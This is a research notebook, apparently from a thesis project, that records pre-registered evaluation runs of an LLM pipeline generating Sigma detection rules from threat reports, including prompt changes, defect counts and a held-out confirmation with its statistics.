| S3 exact (n = 53) | 12 | 13 | 2 gained, 1 lost; p = 1.0 |
| S1 valid first rule (n = 60) | 56 | 55 | p = 1.0 |
| S4 ATT&CK F1 (n = 34) | 0.191 | 0.164 | −0.027, 95% CI [−0.088, +0.025] |
| S5 detection F1 (n = 51) | 0.286 | 0.272 | −0.014, 95% CI [−0.086, +0.050] |
| Tokens / seconds per case | — | — | no difference (CIs span zero) |
`diagnose_logsource.py` (over parsed first rules; denominators 56 → 55): Change 26's measure,
first rule = top suggestion, **47/56 → 35/55**; per field category 23 → 22, product 32 → 31,
service 49 → 43; buckets right_suggested 22 → 21, overridden 0 → 1, ranked_low 10 → 10,
followed_wrong 20 → 20, wrong_elsewhere 3 → 2. Post-hoc: S3 had the rule used the top
suggestion 11/56 → 20/55. The attack-vector stage was unchanged, and its numbers match step (d):
web telemetry on non-web gold 14/45; example copies in the vector 2 → 1, in the rules 2 → 1
(`0033cf83`, the same case as in step d).
S3 against chance (descriptive): 14/55, 95% Wilson [0.158, 0.383], p = 0.082; p < 0.05 needs
≥ 15/55.
Risks stated before the run: (1) dilution — "other category" 13 → 14, no sign of it; (2) the
service form replacing a right category — the service form was never used; (3) S5 — no
detectable change.

### Where the gain went (read case by case; post-hoc)
- **The rule writer adds a product the suggestion does not have.** 10 cases have a right top
  suggestion and a first rule that does not score: **8 are web gold**, and in **6** of them the
  rule adds a product (and often a service) — `fortigate`, `iis`/`owa`, `sitecore`/`shell`,
  `http`/`web`, and twice `webserver` as the product; in 2 the first rule does not parse. The
  other 2: `e710a880` (does not parse) and `a62298a3` (an initial-access web rule first,
  `sysaid`/`httpd`). The model reads Sigma's `product` as the attacked application; in Sigma it
  is the platform that writes the log, and SigmaHQ's web rules have none (13 of 13 `webserver`,
  29 of 29 `proxy` rules in the main set). The rule writer never sees the table.
- **The service form is never suggested** (0 of 60). The 4 reachable service-based gold rules
  (Windows Security ×3, zeek/http) get host categories (`process_creation`…) or `webserver`,
  which are plausible choices; the table alone did not change that.
- The 2 suggestion losses: `29fd07fc` → `file_event`; `b7155193` → none: the analysis answer
  failed to parse ("Invalid \escape") — defect 5, here in the analysis stage.
- Case `9a2d8b3e`, which looped in the analysis stage in all three previous runs, finished
  without a cut answer; 1 cut call in the run (6 in step d, 7 in step c). One run: not a finding.

### Cumulative, against baseline v2 (not pre-registered as a test)
S3 paired 6 → 14 of 54 (9 gained, 1 lost), exact McNemar p = 0.021 — the sixth paired
comparison in Phase 2 (Bonferroni-style threshold 0.0083): not conclusive. S5 +0.053, CI
[−0.029, +0.144]; S4 −0.020, CI spans zero.

### Reading
- **The pre-registered primary moved: the complete table makes the analysis stage's log source
  right far more often** (13 → 23 of 60, p = 0.013), almost entirely on web gold (0 → 9), and
  its suggestions are now real SigmaHQ log sources in 59 of 60 cases.
- **S3 did not follow, because the next stage rewrites the product.** The same throughline as
  defect 11 (§6.4.4): a stage gets it right, a later stage changes it. It now matters beyond
  S3: a rule converted to a SIEM query with an invented product would target the wrong index.
- Proposed next (user's decision): tell the rule writer what the table says about the
  recommended log source's absent fields, and what `product` means in Sigma — prompt only.

### Limitations to disclose
- The case readings above (the 6 added products, the service-form cases) are post-hoc.
- The primary is significant at 0.05 as this step's single pre-registered primary; it is one
  run, on the tuning cases (plan 2.9).

---

## 2026-09-26 — Change 29 (plan 2.6b): the rule writer is told what the recommended log source leaves out, and what `product` means (code done; run next)

### Motivation
Change 28's run: the analysis stage's suggestion became right for 9 of 12 web gold cases
("webserver", no product), but S3 did not move because the rule writer added a product. The
committed measure written for this step (below) counts it on that run: **of the 50 first
rules that keep the suggested category, 15 add a field the suggestion lacks — 14 a product**,
13 of them `webserver` rules given the attacked software (`fortigate`, `mikrotik`,
`barracuda`, `globalprotect`, `confluence`, `manageengine_supportcenter_plus`…, and `webserver`
itself 3 times). SigmaHQ's 13 `webserver` and 29 `proxy` rules carry no product. The rule
writer never sees the table. (In step d the count is 0 — the old web suggestions carried
the invented "linux-windows/apache-iis" product themselves.)

### Design (user, 2026-09-26: go ahead; prompt only, the model still decides)
- **`absent_fields_note(suggestion, table)`** (`sigma_logsource.py`), appended to the
  "Log Source for the First Rule" block after the confidence line: what SigmaHQ's rules leave
  out of the recommended log source, **from the committed table** — a category source has no
  service; a category whose rules name no product (web server, proxy…) has none either; the
  service form has no category; a category suggested without the product its rules do use
  gets them listed ("name a product: linux, macos or windows"), not forbidden. A log source
  the table does not know gets nothing. The analyst's confirmation gets no note.
  E.g. "In SigmaHQ's rules this log source has no `product` and no `service`: leave them out."
- **One bullet in generation instruction 5**, next to the existing `service:`/`version:`
  bullets: "`product:` names what produces the log (the operating system, platform or
  appliance whose log it is), not necessarily the software the attack targets. Leave it out
  when that log source has none." ("not necessarily": for application logs the targeted
  application is what writes the log.)
Unchanged: the analysis stage (its prompt and table), every other stage, Change 26's section.

### Verification
Tests first, seen failing: **19 tests** (`tests/test_first_rule_absent_fields.py`) — the note
for each form (no product, product present, missing product named, service form, unknown
sources silent); the block (note after the confidence line; no table → as before; analyst
confirmation → no note); the prompt bullet; the generation stage passes the committed table
(stub client); the measure. Change 26's 10 tests pass unchanged. Full suite **387 passed**.

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2f_product`, `eval/results/p2f_product60.jsonl`; paired against
**`p2e_table60.jsonl`**.
- **Primary: S3, paired** (`compare_runs.py`) — reference run 14/55 scored.
- Mechanism (`diagnose_logsource.py`, "Change 29 measure", committed before the run): first
  rules on the suggested category that add a product / a service / either — reference **14 /
  8 / 15 of 50**.
- Secondary: Change 26's measure (first rule = top suggestion, 35/55); S3 per field (product
  31/55, service 43/55); `compare_suggestions.py` as a consistency check (the analysis stage is
  unchanged; 23/60); S1, S4, S5; copies (`count_example_copies.py`; 1 in the vector, 1 in the
  rules); cut answers.
- **Reachable, not predicted:** 6 web gold cases lost S3 only to an added product in the
  reference run (2 more first rules did not parse).
- **Risk stated before the run:** the `product` bullet could make the rule writer drop a
  correct product (e.g. `windows`) — watched via the product field and the S3 losses.

---

## 2026-09-26 — Measures for the shared run (Changes 30–32), written during the Change 29 run (eval only)

Fixed before the changes they measure are written (user, 2026-09-26: prepare the shared run
while 2.6b runs). No pipeline or harness file touched; the run imports none of these files.
- **Change 30 (defect 15 at its cause):** `eval/probe_attack_vector.py` gains a
  **`placeholders`** marker group — the exact placeholders the rewritten examples will use
  (`<attachment>`, `<loader>`, `<run-key value>`, `<endpoint>`, `<parameter>`, `<patch file>`,
  `<patch password>`, `<patch helper>`, `<patch script>`, `<vendor binary>`, `<setuid
  binary>`); a placeholder in an answer is a copy by the usual criterion. The old markers stay
  (they should fall to 0). `count_example_copies.py` also counts **payload patterns absent from
  the input** (`ungrounded_patterns`; `inferred_from_class` excluded) — an upper bound on
  invented patterns, since a real string written as a regex also counts. 3 tests, written
  first and seen failing.
- **Changes 31 (ATT&CK ID check) and 32 (at most 10 techniques):** new
  `eval/count_techniques.py` — per case the technique IDs the analysis stage **wrote** (after
  Change 31: kept `ttp_mappings` + recorded `ttp_dropped_ids`), the ones ATT&CK does not have,
  rules tagged with such an ID, and cut answers; summary: median / max / cases over 10. Valid
  IDs: `backend/pipeline/attack_technique_ids.json`, to be built from the local ATT&CK
  collection (691 IDs: 216 techniques, 475 sub-techniques; `T1562.339` absent) after the run.
  **8 tests — written together with the code, not seen failing first** (a lapse in the
  tests-first rule). Checked instead by deliberate bugs: 4 mutations of the code; 3 were
  caught, the fourth (">10" → "≥10") was not, so a boundary test (exactly 10 is not over 10)
  was added and catches it.
Full suite **398 passed**.

---

## 2026-09-26 — Correction: generation and review do not run at temperature 0; prompt review written

Found while reviewing the prompts (user's request; `thesis/PROMPT_REVIEW.md`). The notes and
several entries say the pipeline runs at "temperature 0". It does for the attack-vector, PoC
and analysis stages; **generation calls the model at 0.3 and review at 0.2**
(`stage_generate.py`, `stage_review.py`, unchanged since before baseline v1). Those two stages
write and rewrite the rules S3–S5 score, so part of the case-level churn between two runs is
sampling — how much is unmeasured. No result changes; every paired comparison already treats
churn as noise. The defect-19 explanation is unaffected (the loops are in the analysis stage,
which does run at 0). Chapter 7 item 15 corrected.

The prompt review itself (no pipeline change) is in `thesis/PROMPT_REVIEW.md`: five patterns
with their evidence — the hand-written examples outweigh everything else (143 of 150 tactic
tags in the Change 28 run use the example's underscore style, against 3,021 of 3,021 hyphenated
in SigmaHQ's main set and 389 of 389 in the gold rules; pySigma flags each); model-made results
handed on as facts ("strings a real attacker MUST produce"); competing absolute orders; the
review rewriting the scored rules without the log-source decision (unmeasured — rows keep only
the reviewed rules); YAML inside JSON. Five prompts are unused. Its candidate changes are
proposals for the user; the counts in it come from one-off scripts over committed result files
and need committed measures before being cited.

---

## 2026-09-26 — Change 33's measure (prompt review item 1, added to the shared run by the user)

User, 2026-09-26: the rule writer's example fix joins the shared run (Changes 30–33). Its
measure, written first and seen failing: **`eval/count_rule_conventions.py`** (5 tests) —
multi-word tactic tags by style, pySigma "Invalid MITRE ATT&CK tagging" issues, rules with the
old example id, cases with a duplicate id, rules still carrying the new placeholder id.
| Run | Tactic tags underscore / hyphen | pySigma tag issues | Old example id | Cases with a duplicate id |
|---|---|---|---|---|
| `baseline60_v2.jsonl` | 152 / 14 | 158 | 2 | 0 |
| `p2d_web_bias60.jsonl` | 140 / 18 | 140 | 0 | 0 |
| `p2e_table60.jsonl` | 137 / 6 | 136 | 2 | 1 |
**Correction to the previous entry:** its "143 of 150" came from a one-off count that also
matched text outside the `tags` field; the committed measure gives **137 of 143** on the same
run. The review document is corrected; the conclusion is unchanged.

---

## 2026-09-26 — Change 29 measured (plan 2.6b): S3 rises; the rule writer no longer adds a product

`eval/results/p2f_product60.jsonl`, arm `p2f_product`, code `e692701` (Changes 22 + 24–29), same
60 cases, 160.5 min, no relaunch, no manual step; no pipeline or harness file changed during
the run. **CITABLE.** Answers cut at the limit: 1 call in 1 case.

### Pre-registered measures, against `p2e_table60.jsonl`
| Measure | Before | After | Test / tool |
|---|---|---|---|
| **Primary: S3 exact, paired (n = 55)** | **14** | **21** | **8 gained, 1 lost; exact McNemar p = 0.039** (`compare_runs.py`) |
| Mechanism: first rules on the suggested category that add a product / a service / either | 14 / 8 / 15 of 50 | **0 / 0 / 0 of 53** | `diagnose_logsource.py`, "Change 29 measure" |
| First rule = top suggestion (Change 26's measure) | 35 / 55 | **53 / 56** | same |
| S3 per field: product / service | 31 / 43 of 55 | 38 / 50 of 56 | same |
| Top suggestion = gold, all 60 rows (consistency: the analysis stage is unchanged) | 23 | 23 | 1 gained, 1 lost; p = 1.0 (`compare_suggestions.py`) |
| S1 valid first rule (n = 60) | 55 | 56 | p = 1.0 |
| S4 ATT&CK F1 (n = 37) | 0.151 | 0.149 | −0.002, 95% CI [−0.041, +0.045] |
| S5 detection F1 (n = 53) | 0.274 | 0.303 | +0.029, 95% CI [−0.024, +0.085] |
| Tokens / seconds per case | — | — | no difference |
Buckets: right_suggested 21 → 22, overridden 1 → 0, wrong_elsewhere 2 → 0, followed_wrong 20 → 23.
Post-hoc: S3 had the rule used the top suggestion verbatim 20/56 — S3 (21/56) is now at the
ceiling the suggestion sets. **Stated risk (dropping a correct product): not seen** — the
product field is right more often (31 → 38).

### The changed cases (read case by case)
- **All 6 cases "reachable" in the plan were gained** — the web gold rules that lost S3 only to
  an added product (`20c6ed1c` sitecore/shell, `b014ea07` and `fce2c2e2` webserver, `a2e97350`
  fortigate, `f0500377` http/web, `181f49fa` iis/owa): each first rule is now `webserver` with
  no product and no service.
- `a62298a3`: the first rule now follows the `process_creation` suggestion instead of an
  initial-access web rule (`sysaid`/`httpd`).
- `29fd07fc` gained and `64a871dd` lost with their **suggestions**, which swapped between
  `process_creation` and `file_event` from one run to the next — the analysis stage's own
  run-to-run variation (its code is unchanged), cancelling out in the consistency check.

### Cumulative, against baseline v2 (not pre-registered as a test)
S3 paired **6 → 21 of 54, 16 gained, 1 lost, exact McNemar p < 0.001** (0.0003) — the seventh
paired comparison in Phase 2; it passes a Bonferroni-style threshold for seven (0.0071). S5
+0.082, 95% CI [−0.011, +0.181]; S4 −0.023, CI spans zero.
S3 against chance (descriptive; the pre-registered test is for the held-out run, plan 2.9):
21/56 = 0.375, 95% Wilson [0.260, 0.506], one-sided p < 0.001 — above chance on the tuning
cases for the first time.

### Reading
- A generated note — what SigmaHQ's rules leave out of the recommended log source — and one
  sentence on what `product` means removed the added products entirely (15 → 0) and moved S3
  by exactly the cases it could reach. Nothing is enforced; the model chose.
- Phase 2's log-source chain now holds end to end: the rule follows the suggestion in 53 of 56
  cases, so S3 is limited by the analysis stage's suggestion (23 of 60 right).
- `[DISCLOSE]` All of this is on the 60 tuning cases; the claim waits for the held-out run.

### Other counts on this run (the shared run's reference)
Copies (`count_example_copies.py`): in the vector 1, in the rules 1 (`0033cf83`), anywhere 6;
payload patterns absent from the input 62 in 34 cases. Conventions
(`count_rule_conventions.py`): tactic tags underscore / hyphen 141 / 8, pySigma tag issues 145,
old example id 1 rule, cases with a duplicate id 0.

---

## 2026-09-26 — The shared run: Changes 30–33 (defect 15 a+b, plan 2.7, plan 2.8, prompt review item 1) — code done; run next

User decisions (2026-09-26): 2.6b runs alone first (done), then one run carries four changes,
each with its own committed measure; their effect on S3–S5 is reported as joint (Chapter 5,
"Attribution"). All tests were written before the code (the Change 31/32 measures' tests with
their code — see "Measures for the shared run"), most while the Change 29 run was in progress;
the pipeline edits were made after it finished.

### The four changes
| Change | What | Code / prompt |
|---|---|---|
| **30** — defect 15 at its cause (options a + b) | The attack-vector examples keep their structure but every invented value becomes a placeholder (`<attachment>.iso`, `<loader>.dll`, `<run-key value>`, `/<endpoint>`, `<parameter>`, `<patch file>`, `<patch password>`, `<patch helper>`, `<patch script>`, `<vendor binary>`, `/usr/bin/<setuid binary>`), also in the inline field examples; a note says the examples are invented, their values are placeholders, and nothing in them may be reused — "take every value from the input text or the PoC code". Generic tool names (`rundll32.exe`, `Upgrade: websocket`) stay | prompt |
| **31** — plan 2.7, ATT&CK ID check | `backend/pipeline/attack_ids.py`: the analysis stage's technique IDs that ATT&CK does not have are dropped and recorded (`ttp_dropped_ids`, carried to the rows); never repaired. Valid IDs: `attack_technique_ids.json`, **691** IDs built by `scripts/build_attack_technique_ids.py` from the local ATT&CK collection (216 techniques, 475 sub-techniques) | code (validation + record) |
| **32** — plan 2.8 | Analysis prompt, technique part: "5. List at most the 10 most relevant techniques, most relevant first" | prompt |
| **33** — prompt review item 1 | The rule writer's example: tactic tag `attack.credential-access` (hyphen), id `<new UUID>` (not a UUID, so Change 9 replaces a copy); instruction 11 asks for SigmaHQ's hyphenated tactic names | prompt |
Unchanged: every other prompt and stage; the Change 28 table and Change 29 note.

### Verification
New tests: Change 30 — 5 (`tests/test_attack_vector_placeholders.py`; no old example value left,
only counted placeholders, all of them present, the note, the structure kept); Change 27's
marker test updated (its example names left the prompt by design; it now checks the
placeholders). Change 31 — 9 (`tests/test_attack_id_check.py`; kept in order / dropped and
recorded, invalid sub-technique not repaired, blank and non-dict entries, the committed list
of 691, the check and its measure read one file, the stage, the rows). Change 32 — 3
(`tests/test_technique_limit.py`). Change 33 — 6 (`tests/test_generation_example.py`; no
underscore tactic anywhere in the prompt, the example's tags, instruction 11, the old id gone
and the new one not a UUID, a copy replaced by Change 9, the example still a complete rule).
All seen failing before the code except the ones that pin what is kept. Full suite **426
passed**.

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2g_shared`, `eval/results/p2g_shared60.jsonl`; paired against
**`p2f_product60.jsonl`**. References computed on it with the committed tools:
| Change | Measure (tool) | Reference |
|---|---|---|
| 30 | example text in the vector / in the rules / anywhere, incl. placeholders (`count_example_copies.py`) | 1 / 1 / 6 (placeholders 0) |
| 30 | payload patterns absent from the input — upper bound (same) | 62 in 34 cases |
| 31 | technique IDs written that ATT&CK does not have; rules tagged with one (`count_techniques.py`) | 0 in 0 cases; 0 |
| 32 | techniques written per case: median / max / cases over 10 (same) | 5 / 18 / 12 |
| 32 | cases with an answer cut at the limit (same) | 1 |
| 33 | tactic tags underscore / hyphen; pySigma tag issues (`count_rule_conventions.py`) | 141 / 8; 145 |
| 33 | rules with the old example id; cases with a duplicate id; placeholder ids left (same) | 1; 0; 0 |
| joint | S3 paired (`compare_runs.py`) | 21 of 56 scored |
| joint | top suggestion = gold, all rows (`compare_suggestions.py`) | 23 / 60 |
| joint | S1, S4 (n = 38), S5 (n = 54) (`summarise.py`); first rule = top suggestion, added fields (`diagnose_logsource.py`) | 56/60, 0.158, 0.298; 53/56, 0/53 |
**Expected little change for 31 and 32 on this reference** (said before the run): invented IDs
were 90–192 in 1–4 cases per run up to step (d), all in answers that ran away (lists of
102–111 techniques); since Change 28 there are none and lists stop at 18 — post-hoc, two runs,
cause unknown. The two changes stay as guards; their measures will show whether that holds.
**Risks stated before the run:** (1) placeholder examples may teach the attack-vector stage
less, so its answers — and the suggestions built on them — could get worse (watched: the
suggestion measure, web labels on non-web gold 15/46, S3); (2) the stage may copy placeholders
literally (counted); (3) the 10-technique cap could cut gold techniques (S4; in the Change 25
data 21 of the 24 gold techniques found were in the first 10); (4) none expected on S4 from the
hyphen tags (S4 compares techniques only).

---

## 2026-09-26 — The shared run measured (Changes 30–33): each change did its job; the joint scores held

`eval/results/p2g_shared60.jsonl`, arm `p2g_shared`, code `a6e9157` (Changes 22 + 24–33), same
60 cases, 154 s per case, no relaunch, no manual step; no pipeline or harness file changed during
the run. **CITABLE.** No answer cut at the limit.

### Pre-registered measures, against `p2f_product60.jsonl`
| Change | Measure (tool) | Before | After |
|---|---|---|---|
| **30** | example text in the vector / in the rules / anywhere (`count_example_copies.py`) | 1 / 1 / 6 | **0 / 0 / 0** (no placeholder copied) |
| 30 | payload patterns absent from the input — upper bound (same) | 62 in 34 cases | 62 in 35 cases |
| **31** | technique IDs written that ATT&CK does not have (`count_techniques.py`) | 0 | 1 in 1 case (`0033cf83`: `T1086`, not in the current ATT&CK data) — **dropped and recorded** |
| 31 | rules tagged with such an ID (same) | 0 | 0 |
| **32** | techniques written per case: median / max / cases over 10 (same) | 5 / 18 / 12 | **10 / 10 / 0** |
| 32 | cases with an answer cut at the limit (same) | 1 | 0 |
| **33** | tactic tags underscore / hyphen (`count_rule_conventions.py`) | 141 / 8 | **0 / 144** |
| 33 | pySigma "Invalid MITRE ATT&CK tagging" issues (same) | 145 | **2** |
| 33 | rules with the old example id / cases with a duplicate id / placeholder ids left (same) | 1 / 0 / 0 | 0 / 0 / 0 |
| joint | **S3 exact, paired (n = 49)** (`compare_runs.py`) | 18 | 20 — 3 gained, 1 lost; p = 0.625 |
| joint | S1 valid first rule (n = 60) | 56 | 52 — 7 lost, 3 gained; p = 0.344 |
| joint | S4 ATT&CK F1 (n = 33) | 0.146 | 0.138 — −0.008, 95% CI [−0.071, +0.049] |
| joint | S5 detection F1 (n = 48) | 0.300 | 0.286 — −0.014, 95% CI [−0.092, +0.067] |
| joint | top suggestion = gold, all rows (`compare_suggestions.py`) | 23 | 23 — 4 gained, 4 lost; p = 1.0 (web gold 9 → 6, other 14 → 17) |
| joint | first rule = top suggestion; added fields (`diagnose_logsource.py`) | 53/56; 0 | 50/52; 0 |
Also: rules per case 4.00 → 3.65 (95% CI [−0.78, +0.03]); tokens and seconds no difference; S2
(mean pySigma issues per rule, `summarise.py`) **0.77 → 0.00** — see the reading. Attack-vector
web telemetry on non-web gold 15/46 → 12/43.
**Stated risks:** (1) placeholders teaching less — the suggestion measure is unchanged overall
(23 = 23), but web gold suggestions fell 9 → 6 (3 cases; within the analysis stage's run-to-run
swaps seen before, not established either way); (2) placeholder copies — none; (3) the cap
cutting gold techniques — S4 no detectable change; (4) S4 from the tags — none.

### Read case by case (post-hoc)
- **S1: 3 of the 7 lost first rules are defect 5** — the generation answer failed to parse
  ("Invalid \escape", a backslash in a Windows path inside the JSON string), on both attempts,
  so those cases have no rules (`c5a178bf`, `b014ea07`, `ec3a3c2f`). The log has 6 such escape
  failures (the Change 29 run: 1). None of Changes 30–33 touched backslashes or the output
  format; the cluster is recorded, not attributed. The other 4 are ordinary YAML errors, of the
  kind that swap between runs (3 were gained the same way).
- **Change 32's cap became a quota:** asked for "at most the 10 most relevant", the analysis
  now lists exactly 10 in most cases (median 5 → 10). The rules did not follow: technique tags
  on the first rule, median 1 before and after, mean 1.47 → 1.62 (one-off count).
- **S2 was mostly the tag style.** With the hyphenated tags, pySigma's issues per rule fall from
  0.77 to 0.00: S2 in every earlier run mostly measured the example's outdated tag convention.

### Cumulative, against baseline v2 (not pre-registered as a test)
S3 paired **6 → 22 of 50 (18 gained, 2 lost), p < 0.001**; S5 +0.087, 95% CI [−0.017, +0.193];
S4 −0.024, CI [−0.067, 0.000]; rules per case −0.50, CI [−1.03, −0.03]. S3 against chance
(descriptive; the test is for the held-out run): 22/52 = 0.423, 95% Wilson [0.299, 0.558].

### Reading
- Each change did what it was built for, on its own measure: copies of the examples 0 (defect
  15 at its cause), tags in SigmaHQ's style (pySigma issues 145 → 2), technique lists bounded
  (over 10: 12 → 0), invented IDs checked. None moved S3, S4 or S5 detectably — as expected for
  31–33, and for 30 its purpose was rule quality (no invented names in rules), not S3.
- Open: the quota effect of "at most 10"; the defect-5 cluster (prompt review P5, YAML in
  JSON); web gold suggestions 9 → 6 (watch in the held-out run).
- **This is the last planned run on the tuning cases.** Next: plan 2.9, the held-out
  confirmation, where the pre-registered chance test is applied.

---

## 2026-09-26 — Phase 2 frozen; the held-out cases drawn; the confirmation's plan fixed before any run (plan 2.9)

### Freeze (user, 2026-09-26)
The Phase 2 pipeline is **frozen at `a6e9157`** (Changes 22 + 24–33); no pipeline or harness file
changes until both held-out runs are done. Open items — the "at most 10" quota, the defect-5
cluster, the prompt review's candidates, the retrieval findings — go to the next phase: they
concern rule quality rather than the log source, and a later confirmation can use the 182
corpus cases still unused after this draw.

### The draw — `eval/draw_heldout.py`, once
6 tests written first (`tests/test_draw_heldout.py`; seen failing): used ids from every result
file (backups included), no used case drawn, reproducible, manifest lines kept verbatim, the list
written once (the script refuses to overwrite it), and the committed list (60 distinct manifest
cases, none in the tuning results). Run once: corpus 303 cases (the harness's own filter); 61
ever run, in any result file; **242 never run; 60 drawn** with the harness's stratified sampler,
seed 0 → **`eval/manifest_heldout.jsonl`**, committed before any run on it. Composition:
`process_creation` 24, `webserver` 12, `file_event` 7, no category (service-based) 6, `proxy` 3,
`registry_set` 2, `image_load` 2, one each of `registry_event`, `dns_query`, `ps_script`,
`registry_add`. Inputs checked offline: all 60 load; page snapshots on disk; all 4 GitHub code
links have recorded snapshots. Only the categories above were looked at — no output exists.

### Measurement plan (fixed before any held-out run)
**Runs** (same flags as every Phase 2 run, `--no-web-enrich`; no `--sample` — the file holds the 60):
1. **Final pipeline** — code `a6e9157` (the working tree at the commit of this entry; no pipeline
   file differs), arm `heldout_final`, `eval/results/heldout_final60.jsonl`,
   `--manifest eval/manifest_heldout.jsonl`.
2. **Baseline v2's code** — commit `5627e91`. Confirmed as baseline v2's code: no pipeline,
   harness or scorer file differs between it and the commit that recorded baseline v2's result
   (`8327c9b`), and `eval/scorers.py` is unchanged since, so both arms are scored by identical
   code. Run from a separate checkout of `5627e91` with the local, uncommitted data linked in;
   arm `heldout_v2`, `eval/results/heldout_v2_60.jsonl`.
Run 1 first, then run 2. **Nobody reads either run's rows or scores until both are finished**
(progress lines only). Both must be CITABLE.
**Primary — Phase 2's exit test (pre-registered 2026-09-26 as "S3 against chance", revised the same
day to apply here):** S3 of run 1 against the null 0.173 — exact binomial, one-sided, alpha 0.05,
with the 95% Wilson interval (`summarise.py`). Applied once.
**Secondary — did Phase 2 improve unseen cases?** Run 2 → run 1, paired (`compare_runs.py`): S3
(exact McNemar), S1, S4, S5, cost; `compare_suggestions.py`; the diagnosis. Reported next to the
tuning-set result (baseline v2 → shared run: S3 6 → 22 of 50) — descriptive, no test of the
difference.
**Failures, decided now:** in run 1 a cut answer is a scored model failure (Change 24); an
infrastructure failure stops and resumes the run. Baseline v2's code predates Change 24: an
unbounded answer runs to the call's timeout and its harness stops at that case. **If run 2 stops on
the same case three times, that case is removed from run 2 by a documented manual step, reported as
a baseline failure, and left out of the paired comparison (both arms).** The primary test on run 1
is unaffected.

### Baseline v2's checkout, prepared (no run yet)
`git worktree add --detach ../SigmaAssistant-baseline-v2 5627e91` (outside the repository;
`git worktree remove` undoes it). Linked in, read-only use: `.env`, `data/chroma_db`, `data/sigma`,
`eval/snapshots`. Its harness gets the inputs by absolute path from this repository —
`eval/manifest_heldout.jsonl`, `eval/github_manifest.jsonl`, `eval/contamination.jsonl`; the latter
two (and `eval/manifest.jsonl`) are unchanged since `5627e91`, so **both arms get identical inputs;
only the code differs**. Checks: its own suite, **203 passed** — the count baseline v2's preflight
reported, an independent confirmation that this is baseline v2's code; both harnesses' dry runs
load the same 60 cases (2 flagged as contaminated, reported apart as usual).

---

## 2026-09-27 — Held-out run 2 stopped on one case; the pre-registered rule applied

The overnight chain (one background command, kept awake with `caffeinate`): **run 1 (final
pipeline) finished 60 of 60** (preflight passed 22:40; 156.8 min; wrapper exit 0). Run 2 (baseline
v2's code, `5627e91`) passed its preflight (01:23; 203 tests; smoke CITABLE), wrote 14 rows
(01:28–02:28), then **stopped at case `54e57ce3` six times** — the first stop and five relaunches,
each after about 33 minutes — every time on the analysis call ("APITimeoutError: Request timed
out"); the wrapper gave up (exit 2) at 05:17. No other case failed. At 06:13 the Spark answered
(HTTP 200) and the VPN was up: an infrastructure cause is not indicated; an unbounded answer on
code without Change 24's output limit is (the case that plan anticipated).
**Rule fixed before the run** (entry "Phase 2 frozen…"): a case run 2 stops on three times is
removed from run 2 by a documented manual step, reported as a baseline failure, and left out of the
paired comparison (both arms). Applied: `eval/manifest_heldout_without_54e57ce3.jsonl` = the
held-out list minus that line (59 cases; written by a one-off script with assertions, committed
before the resume). Run 2 resumes on it — same output file, so its 14 rows are kept. No row or score
of either run has been read. The primary test on run 1 (all 60) is unaffected.

### Run 2 resumed; a second case stopped three times — the rule applied as written (decided before any score was read)
The resume (preflight passed 06:14; resumed 06:19) ran 44 of its 45 cases normally. The last,
**`af688c76`**, stopped on the analysis call (timeout) at its first attempt and at relaunches 1 and 2
— **three stops** (the watcher that was to trigger the manual step fired at 10:11) — then **finished
at relaunch 3**, before the manual step was taken (wrapper exit 0; run 2 = 59 rows).
**Decision, made before reading any row or score of either run:** the pre-registered rule says a
case that stops three times is removed and left out of the paired comparison; `af688c76` stopped
three times, so **it is excluded, like `54e57ce3`**. Keeping it because a row happened to appear on
the fourth attempt would be deciding after the fact. For transparency the paired comparison is also
reported **with** it, labelled as a sensitivity check.
Files: `eval/results/heldout_v2_60.jsonl` — all 59 rows as written (kept unchanged);
`eval/results/heldout_v2_rule.jsonl` — the same minus `af688c76` (58 rows; written by a one-off
script with assertions: 59 unique held-out ids, `54e57ce3` absent). The paired comparison uses the
latter; the primary test on run 1 uses all 60 rows.

---

## 2026-09-27 — Held-out confirmation measured (plan 2.9): Phase 2's exit criterion is met on unseen cases

Run 1 — `eval/results/heldout_final60.jsonl` (final pipeline, frozen `a6e9157`; arm `heldout_final`;
60 rows; 156.8 min; **CITABLE**; 2 answers cut at the limit, in 2 cases, scored as usual). Run 2 —
`eval/results/heldout_v2_60.jsonl` (baseline v2's code `5627e91`; arm `heldout_v2`; 59 rows;
**CITABLE**), paired through `eval/results/heldout_v2_rule.jsonl` (58 rows, rule applied). Analysed in
the pre-registered order, after both runs had finished and the exclusion had been decided.

### Primary — the exit test (applied once, as pre-registered)
**S3 of the final pipeline on the held-out cases: 25 / 55 = 0.455, 95% Wilson [0.330, 0.585];
one-sided exact binomial against 0.173: p = 1.2 × 10⁻⁶** (`summarise.py`; p < 0.05 needed ≥ 15/55).
Clean cases (no detection rule in the input): 25/54. **Phase 2's exit criterion — S3 significantly
above the null baseline — is met, on cases no Phase 2 change was designed on.**

### Secondary — did Phase 2 improve unseen cases? (baseline v2's code → final pipeline, paired)
| Metric (`compare_runs.py`, rule applied) | n | Baseline v2 code | Final pipeline | Test |
|---|---|---|---|---|
| **S3 exact** | 50 | **10** | **21** | **14 gained, 3 lost; exact McNemar p = 0.013** |
| S1 valid first rule | 58 | 54 | 53 | p = 1.0 |
| S4 ATT&CK F1 | 38 | 0.208 | 0.207 | −0.001, 95% CI [−0.044, +0.039] |
| S5 detection F1 | 50 | 0.332 | 0.339 | +0.007, 95% CI [−0.057, +0.078] |
| Tokens / seconds / rules per case | 58 | — | — | no difference (CIs span zero) |
**Sensitivity (the excluded `af688c76` included):** S3 11 → 22 of 51, 14 gained, 3 lost, p = 0.013 —
the conclusion does not depend on the exclusion. Both excluded cases (`54e57ce3`, `af688c76`) were
**S3-correct in the final pipeline** (`54e57ce3` after one answer cut at the limit and retried —
Change 24 at work), so excluding them makes the paired comparison conservative.
Unpaired: baseline v2's code 12/55 = 0.218 (95% Wilson [0.129, 0.344], p = 0.234 against chance —
not distinguishable from chance, as on the tuning cases).

### Next to the tuning set (descriptive; no test of the difference)
| | Baseline v2 code | Final pipeline | Paired change |
|---|---|---|---|
| Tuning cases (60, seed 0) | 7/57 = 0.123 | 22/52 = 0.423 | 6 → 22 of 50 (+18 / −2) |
| **Held-out cases (60, never run)** | **12/55 = 0.218** | **25/55 = 0.455** | **10 → 21 of 50 (+14 / −3)** |
The gain holds on unseen cases: smaller in net cases (+11 against +16) because baseline v2 scores
higher on these cases, while the final pipeline's level is the same or higher (0.455 against 0.423).

### The mechanism, on the held-out cases (`diagnose_logsource.py`, `compare_suggestions.py`)
First rule = the analysis stage's top suggestion **48 / 55**; S3 = the suggestion's own ceiling
(25/55 each); first rules adding a product or service the suggestion lacks: 1 of 50. The
